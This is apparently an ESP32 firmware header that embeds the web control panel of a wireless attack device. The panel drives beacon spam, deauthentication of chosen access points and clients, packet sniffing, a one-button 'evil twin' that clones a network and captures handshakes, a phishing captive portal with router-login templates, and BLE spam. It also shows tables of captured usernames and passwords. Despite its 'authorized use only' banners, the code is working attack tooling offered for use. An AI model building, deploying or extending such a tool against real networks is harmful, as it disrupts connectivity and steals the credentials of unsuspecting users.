// Single-page control panel (multi-tab). Served from flash; fully inline
// (no CDN) because the phone joins the ESP32's AP with no internet.
#pragma once
#include <Arduino.h>

const char INDEX_HTML[] PROGMEM = R"HTMLPAGE(
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Recon Panel</title>
<style>
  :root{--bg:#0a0e14;--panel:#121823;--line:#1f2a3a;--txt:#d6e1f0;--muted:#6b7a90;
    --accent:#2ee6a6;--blue:#3b82f6;--danger:#ff5d6c;--warn:#f5c451}
  *{box-sizing:border-box}
  body{margin:0;background:var(--bg);color:var(--txt);
    font:14px/1.45 ui-monospace,Menlo,Consolas,monospace}
  header{position:sticky;top:0;background:#0a0e14ee;backdrop-filter:blur(6px);
    border-bottom:1px solid var(--line);padding:10px 14px;z-index:20}
  h1{margin:0;font-size:15px;letter-spacing:1px}h1 b{color:var(--accent)}
  .sub{color:var(--muted);font-size:11px;margin-top:2px}
  .warn{background:#2a1a12;color:var(--warn);border:1px solid #4a3418;border-radius:7px;
    padding:6px 10px;font-size:11px;margin:8px 14px}
  nav{display:flex;gap:4px;padding:0 10px;overflow-x:auto;border-bottom:1px solid var(--line);
    position:sticky;top:48px;background:#0a0e14ee;z-index:19}
  nav button{background:none;border:0;color:var(--muted);padding:11px 12px;font:inherit;
    border-bottom:2px solid transparent;cursor:pointer;white-space:nowrap}
  nav button.on{color:var(--accent);border-bottom-color:var(--accent)}
  .wrap{padding:12px 14px;max-width:780px;margin:0 auto}
  .tab{display:none}.tab.on{display:block}
  .card{background:var(--panel);border:1px solid var(--line);border-radius:10px;
    padding:12px 13px;margin-bottom:12px}
  .card h3{margin:0 0 8px;font-size:13px;color:var(--txt);letter-spacing:.5px}
  .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(110px,1fr));gap:8px}
  .stat .k{color:var(--muted);font-size:10px;text-transform:uppercase}
  .stat .v{font-size:15px;color:var(--accent);margin-top:2px}
  label{display:block;color:var(--muted);font-size:11px;margin:8px 0 3px}
  input,select,textarea{width:100%;background:#0a0e14;border:1px solid var(--line);
    color:var(--txt);border-radius:7px;padding:9px;font:inherit}
  textarea{resize:vertical;min-height:64px}
  .row{display:flex;gap:8px}.row>*{flex:1}
  button.act{background:var(--accent);color:#05221a;border:0;border-radius:7px;
    padding:10px;font-weight:700;cursor:pointer;margin-top:10px;width:100%}
  button.stop{background:var(--danger);color:#2a0a0e}
  button.sec{background:var(--panel);color:var(--txt);border:1px solid var(--line)}
  .status{font-size:12px;color:var(--muted);margin-top:8px;min-height:15px}
  .on-txt{color:var(--accent)}
  table{width:100%;border-collapse:collapse;font-size:12px;margin-top:8px}
  th,td{text-align:left;padding:6px 5px;border-bottom:1px solid var(--line)}
  th{color:var(--muted);font-size:10px;text-transform:uppercase}
  .mac{color:var(--muted);font-size:10px}
  .pill{display:inline-block;background:#0a0e14;border:1px solid var(--line);
    border-radius:20px;padding:2px 8px;margin:2px;font-size:11px}
  .s-hi{color:var(--accent)}.s-mid{color:var(--warn)}.s-lo{color:var(--danger)}
  footer{color:var(--muted);font-size:10px;text-align:center;padding:16px}
</style>
</head>
<body>
<header>
  <h1>RECON<b>//</b>PANEL</h1>
  <div class="sub" id="dev">connecting…</div>
</header>
<div class="warn">⚠ Authorized / lab use only. Use only on networks &amp; devices you own or are permitted to test.</div>

<nav id="nav">
  <button data-t="recon" class="on">RECON</button>
  <button data-t="attack">ATTACK</button>
  <button data-t="twin">EVIL TWIN</button>
  <button data-t="portal">PORTAL</button>
  <button data-t="ble">BLE</button>
  <button data-t="logs">LOGS</button>
</nav>

<div class="wrap">

  <!-- RECON -->
  <div class="tab on" id="t-recon">
    <div class="card"><h3>DEVICE</h3><div class="grid" id="stats"></div></div>
    <div class="card">
      <h3>WI-FI SCANNER</h3>
      <div class="row">
        <button class="act" id="scan">SCAN</button>
        <button class="act sec" id="auto">AUTO: OFF</button>
      </div>
      <div class="status" id="scSt">idle</div>
      <table><thead><tr><th>SSID</th><th>CH</th><th>ENC</th><th>SIGNAL</th></tr></thead>
      <tbody id="scRows"></tbody></table>
    </div>
  </div>

  <!-- ATTACK -->
  <div class="tab" id="t-attack">
    <div class="card">
      <h3>BEACON SPAM</h3>
      <label>Fake SSIDs (one per line)</label>
      <textarea id="bSsids">Free_WiFi
Starbucks
FBI_Van_7
pwned_01</textarea>
      <label>Duration (sec, 0 = until stop)</label><input id="bSecs" type="number" value="0">
      <div class="row"><button class="act" id="bStart">START</button>
      <button class="act stop" id="bStop">STOP</button></div>
      <div class="status" id="bSt"></div>
    </div>
    <div class="card">
      <h3>DEAUTH</h3>
      <label>Target (from last Wi-Fi scan)</label>
      <select id="dPick"><option value="">— pick an AP —</option></select>
      <div class="row">
        <div><label>BSSID</label><input id="dB" placeholder="AA:BB:CC:DD:EE:FF"></div>
        <div><label>Channel</label><input id="dC" type="number" value="1"></div>
      </div>
      <label>Client MAC (blank = all)</label><input id="dCl" placeholder="broadcast">
      <label>Duration (sec)</label><input id="dSecs" type="number" value="20">
      <div class="row"><button class="act" id="dStart">START</button>
      <button class="act stop" id="dStop">STOP</button></div>
      <div class="status" id="dSt"></div>
    </div>
    <div class="card">
      <h3>SNIFFER / MONITOR</h3>
      <div class="row">
        <div><label>Channel (0 = hop)</label><input id="sfC" type="number" value="0"></div>
        <div><label>Duration (sec)</label><input id="sfSecs" type="number" value="30"></div>
      </div>
      <div class="row"><button class="act" id="sfStart">START</button>
      <button class="act stop" id="sfStop">STOP</button></div>
      <div class="status" id="sfSt"></div>
      <div class="grid" id="sfStats" style="margin-top:8px"></div>
      <div id="sfProbe" style="margin-top:8px"></div>
    </div>
  </div>

  <!-- EVIL TWIN -->
  <div class="tab" id="t-twin">
    <div class="card">
      <h3>EVIL TWIN — one button</h3>
      <div class="warn" style="margin:0 0 8px">Deauth + handshake capture + same-SSID clone +
        captive portal, in one flow. The control AP is replaced by the open clone — reconnect to
        the clone SSID and manage at <b>http://192.168.4.1/panel</b>. Authorized tests only.</div>
      <label>Target (from last Wi-Fi scan)</label>
      <select id="twPick"><option value="">— pick an AP —</option></select>
      <label>SSID to clone</label><input id="twSsid" placeholder="Target SSID">
      <div class="row">
        <div><label>BSSID</label><input id="twB" placeholder="AA:BB:CC:DD:EE:FF"></div>
        <div><label>Channel</label><input id="twC" type="number" value="1"></div>
      </div>
      <div class="row"><button class="act" id="twStart">START EVIL TWIN</button>
      <button class="act stop" id="twStop">STOP</button></div>
      <div class="status" id="twSt"></div>
      <div class="grid" id="twStats" style="margin-top:8px"></div>
    </div>
    <div class="card">
      <h3>PROOF / EVIDENCE</h3>
      <div class="row"><button class="act sec" id="twRef">REFRESH</button>
      <button class="act sec" id="twCsv">EXPORT CSV</button>
      <button class="act stop" id="twClr">CLEAR</button></div>
      <div class="status" id="twEvSt"></div>
      <table><thead><tr><th>Time</th><th>Device MAC</th><th>Password</th><th>Proof</th></tr></thead>
      <tbody id="twRows"></tbody></table>
    </div>
  </div>

  <!-- PORTAL -->
  <div class="tab" id="t-portal">
    <div class="card">
      <h3>CAPTIVE (EVIL) PORTAL</h3>
      <div class="warn" style="margin:0 0 8px">Starting the portal switches the AP to an OPEN
        network with the SSID below. Reconnect to it, then manage via
        <b>http://192.168.4.1/panel</b>. Captured logins appear under LOGS.</div>
      <label>Portal SSID (open)</label><input id="pSsid" value="Free WiFi">
      <label>Template</label>
      <select id="pTmpl"><option value="router">Router login</option>
      <option value="wifi">Wi-Fi access</option></select>
      <div class="row"><button class="act" id="pStart">START</button>
      <button class="act stop" id="pStop">STOP</button></div>
      <div class="status" id="pSt"></div>
    </div>
  </div>

  <!-- BLE -->
  <div class="tab" id="t-ble">
    <div class="card">
      <h3>BLE SCANNER</h3>
      <div class="row">
        <div><label>Duration (sec)</label><input id="blSecs" type="number" value="10"></div>
        <div style="display:flex;align-items:flex-end"><button class="act" id="blScan" style="margin:0">SCAN</button></div>
      </div>
      <div class="status" id="blSt"></div>
      <table><thead><tr><th>Name</th><th>MAC</th><th>RSSI</th></tr></thead>
      <tbody id="blRows"></tbody></table>
    </div>
    <div class="card">
      <h3>BLE BEACON SPAM</h3>
      <label>Duration (sec, 0 = until stop)</label><input id="bsSecs" type="number" value="0">
      <div class="row"><button class="act" id="bsStart">START</button>
      <button class="act stop" id="bsStop">STOP</button></div>
      <div class="status" id="bsSt"></div>
    </div>
  </div>

  <!-- LOGS -->
  <div class="tab" id="t-logs">
    <div class="card">
      <h3>CAPTURED CREDENTIALS</h3>
      <div class="row"><button class="act sec" id="lgRef">REFRESH</button>
      <button class="act stop" id="lgClr">CLEAR</button></div>
      <div class="status" id="lgSt"></div>
      <table><thead><tr><th>User</th><th>Pass</th><th>IP</th></tr></thead>
      <tbody id="lgRows"></tbody></table>
    </div>
  </div>

  <footer>ESP32-S3 Recon Panel · v0.6 · authorized / lab use only</footer>
</div>

<script>
const $=s=>document.querySelector(s), $$=s=>document.querySelectorAll(s);
const j=async u=>(await fetch(u)).json();
const qs=o=>Object.entries(o).map(([k,v])=>k+'='+encodeURIComponent(v)).join('&');
let lastScan=[];

// tabs
$$('#nav button').forEach(b=>b.onclick=()=>{
  $$('#nav button').forEach(x=>x.classList.remove('on'));
  $$('.tab').forEach(x=>x.classList.remove('on'));
  b.classList.add('on'); $('#t-'+b.dataset.t).classList.add('on');
});

// ---- device info ----
async function info(){try{const d=await j('/api/info');
  $('#dev').textContent=`${d.chip} · ${d.cores}c@${d.cpuMHz} · heap ${d.freeHeap/1024|0}KB`;
  $('#stats').innerHTML=[['SSID',d.apSSID],['IP',d.apIP],['Clients',d.clients],
    ['PSRAM',d.psramMB+'M'],['Uptime',d.uptime+'s'],['FW',d.fw]]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');
}catch(e){}}

// ---- recon scan ----
const sig=r=>r>-60?'s-hi':r>-75?'s-mid':'s-lo';
let scanning=false,autoT=null;
async function scan(){if(scanning)return;scanning=true;
  $('#scSt').textContent='scanning… (panel may blink a few seconds)';
  try{await j('/api/scan');}catch(e){}
  // The radio hops channels while scanning, so the phone briefly drops the AP
  // and these fetches fail — ignore the errors and keep polling until done.
  const deadline=Date.now()+15000;
  const poll=async()=>{
    let d=null; try{d=await j('/api/scan/results');}catch(e){}
    if(d&&d.status==='done'){lastScan=d.networks||[];renderScan();
      $('#scSt').textContent=d.count+' networks · '+new Date().toLocaleTimeString();
      scanning=false;return;}
    if(Date.now()<deadline)setTimeout(poll,700);
    else{$('#scSt').textContent='scan timed out — try again';scanning=false;}};
  setTimeout(poll,800);}
function renderScan(){const n=[...lastScan].sort((a,b)=>b.rssi-a.rssi);
  $('#scRows').innerHTML=n.map(x=>`<tr><td>${x.ssid}<div class="mac">${x.bssid}</div></td>
    <td>${x.ch}</td><td>${x.enc}</td><td class="${sig(x.rssi)}">${x.rssi}</td></tr>`).join('');
  const opts='<option value="">— pick an AP —</option>'+
    n.map((x,i)=>`<option value="${i}">${x.ssid} (ch${x.ch})</option>`).join('');
  $('#dPick').innerHTML=opts; $('#twPick').innerHTML=opts;
  window._pn=n;}
$('#scan').onclick=scan;
$('#auto').onclick=e=>{if(autoT){clearInterval(autoT);autoT=null;e.target.textContent='AUTO: OFF';}
  else{e.target.textContent='AUTO: ON';scan();autoT=setInterval(scan,5000);}};
$('#dPick').onchange=e=>{const x=window._pn&&window._pn[e.target.value];
  if(x){$('#dB').value=x.bssid;$('#dC').value=x.ch;}};

// ---- attack ----
$('#bStart').onclick=async()=>{await j('/api/beacon/start?'+qs({ssids:$('#bSsids').value,secs:$('#bSecs').value}));atkStatus();};
$('#bStop').onclick=async()=>{await j('/api/beacon/stop');atkStatus();};
$('#dStart').onclick=async()=>{const r=await j('/api/deauth/start?'+qs({bssid:$('#dB').value,ch:$('#dC').value,client:$('#dCl').value,secs:$('#dSecs').value}));
  $('#dSt').textContent=r.ok?'deauth started':'error: bad BSSID';atkStatus();};
$('#dStop').onclick=async()=>{await j('/api/deauth/stop');atkStatus();};
$('#sfStart').onclick=async()=>{await j('/api/sniffer/start?'+qs({ch:$('#sfC').value,secs:$('#sfSecs').value}));};
$('#sfStop').onclick=async()=>{await j('/api/sniffer/stop');};
async function atkStatus(){try{const d=await j('/api/attack/status');
  $('#bSt').innerHTML=d.beacon?`<span class="on-txt">● broadcasting ${d.beaconN} SSIDs</span>`:'stopped';
  $('#dSt').innerHTML=d.deauth?`<span class="on-txt">● deauthing · ${d.deauthSent} frames</span>`:'stopped';}catch(e){}}
async function sfStatus(){if(!$('#t-attack').classList.contains('on'))return;
  try{const d=await j('/api/sniffer/stats');
  $('#sfSt').innerHTML=d.running?`<span class="on-txt">● sniffing ch${d.channel||'hop'}</span>`:'stopped';
  $('#sfStats').innerHTML=[['mgmt',d.mgmt],['data',d.data],['ctrl',d.ctrl],['beacon',d.beacon],['probe',d.probe],['deauth',d.deauth]]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');
  $('#sfProbe').innerHTML='<div class="k" style="color:var(--muted);font-size:10px">PROBE SSIDS</div>'+
    (d.probeSsids||[]).map(s=>`<span class="pill">${s}</span>`).join('')+
    '<div class="k" style="color:var(--muted);font-size:10px;margin-top:6px">CLIENTS</div>'+
    (d.clients||[]).map(s=>`<span class="pill mac">${s}</span>`).join('');}catch(e){}}

// ---- evil twin ----
$('#twPick').onchange=e=>{const x=window._pn&&window._pn[e.target.value];
  if(x){$('#twB').value=x.bssid;$('#twC').value=x.ch;$('#twSsid').value=x.ssid;}};
$('#twStart').onclick=async()=>{const r=await j('/api/eviltwin/start?'+qs({bssid:$('#twB').value,ssid:$('#twSsid').value,ch:$('#twC').value}));
  $('#twSt').innerHTML=r.ok?'<span class="on-txt">● started — capturing handshake &amp; deauthing; reconnect to the clone SSID</span>':'error: bad BSSID / SSID / channel';};
$('#twStop').onclick=async()=>{await j('/api/eviltwin/stop');$('#twSt').textContent='stopped';};
$('#twRef').onclick=twEvidence;
$('#twCsv').onclick=()=>{location.href='/api/eviltwin/evidence.csv';};
$('#twClr').onclick=async()=>{if(confirm('Clear evidence?')){await j('/api/eviltwin/evidence/clear');twEvidence();}};
async function twPoll(){if(!$('#t-twin').classList.contains('on'))return;
  try{const d=await j('/api/eviltwin/status');
  $('#twStats').innerHTML=[['Phase',d.phase],['Handshake',d.handshake?'✓':'—'],['Victims',d.victims],['Channel',d.ch]]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');}catch(e){}
  twEvidence();}
async function twEvidence(){try{const d=await j('/api/eviltwin/evidence');
  $('#twEvSt').textContent=(d.handshake?'handshake ✓ · ':'no handshake · ')+d.count+' attempts';
  const pr=r=>r==='correct'?'<span class="s-hi">✓ CORRECT</span>':r==='wrong'?'<span class="s-lo">✗ wrong</span>':'<span class="s-mid">? unverified</span>';
  $('#twRows').innerHTML=(d.rows||[]).slice().reverse().map(x=>
    `<tr><td>${(x.t/1000|0)}s</td><td class="mac">${x.mac}</td><td>${x.pass}</td><td>${pr(x.result)}</td></tr>`).join('');}catch(e){}}

// ---- portal ----
$('#pStart').onclick=async()=>{const r=await j('/api/portal/start?'+qs({ssid:$('#pSsid').value,tmpl:$('#pTmpl').value}));
  $('#pSt').innerHTML=r.ok?'<span class="on-txt">● portal running — reconnect to the open SSID, manage at /panel</span>':'error';};
$('#pStop').onclick=async()=>{await j('/api/portal/stop');$('#pSt').textContent='stopped';};

// ---- ble ----
$('#blScan').onclick=async()=>{try{await j('/api/ble/scan/start?'+qs({secs:$('#blSecs').value}));}catch(e){}
  $('#blSt').textContent='scanning…';const dl=Date.now()+($('#blSecs').value*1000+8000);
  const poll=async()=>{let d=null;try{d=await j('/api/ble/scan/results');}catch(e){}
    if(d){$('#blRows').innerHTML=(d.devices||[]).sort((a,b)=>b.rssi-a.rssi).map(x=>
      `<tr><td>${x.name}</td><td class="mac">${x.mac}</td><td class="${sig(x.rssi)}">${x.rssi}</td></tr>`).join('');
      $('#blSt').textContent=(d.running?'scanning… ':'done · ')+d.count+' devices';
      if(!d.running)return;}
    if(Date.now()<dl)setTimeout(poll,1000);};setTimeout(poll,1200);};
$('#bsStart').onclick=async()=>{await j('/api/ble/spam/start?'+qs({secs:$('#bsSecs').value}));bleStatus();};
$('#bsStop').onclick=async()=>{await j('/api/ble/spam/stop');bleStatus();};
async function bleStatus(){try{const d=await j('/api/ble/status');
  $('#bsSt').innerHTML=d.spam?`<span class="on-txt">● spamming · ${d.spamSent} beacons</span>`:'stopped';}catch(e){}}

// ---- logs ----
async function logs(){try{const d=await j('/api/portal/creds');
  $('#lgSt').textContent=d.count+' captured';
  $('#lgRows').innerHTML=(d.creds||[]).reverse().map(x=>
    `<tr><td>${x.user}</td><td>${x.pass}</td><td class="mac">${x.ip}</td></tr>`).join('');}catch(e){}}
$('#lgRef').onclick=logs;
$('#lgClr').onclick=async()=>{if(confirm('Clear captured credentials?')){await j('/api/portal/clear');logs();}};

// pollers
info();setInterval(info,4000);
setInterval(()=>{atkStatus();sfStatus();bleStatus();twPoll();},2000);
</script>
</body>
</html>
)HTMLPAGE";
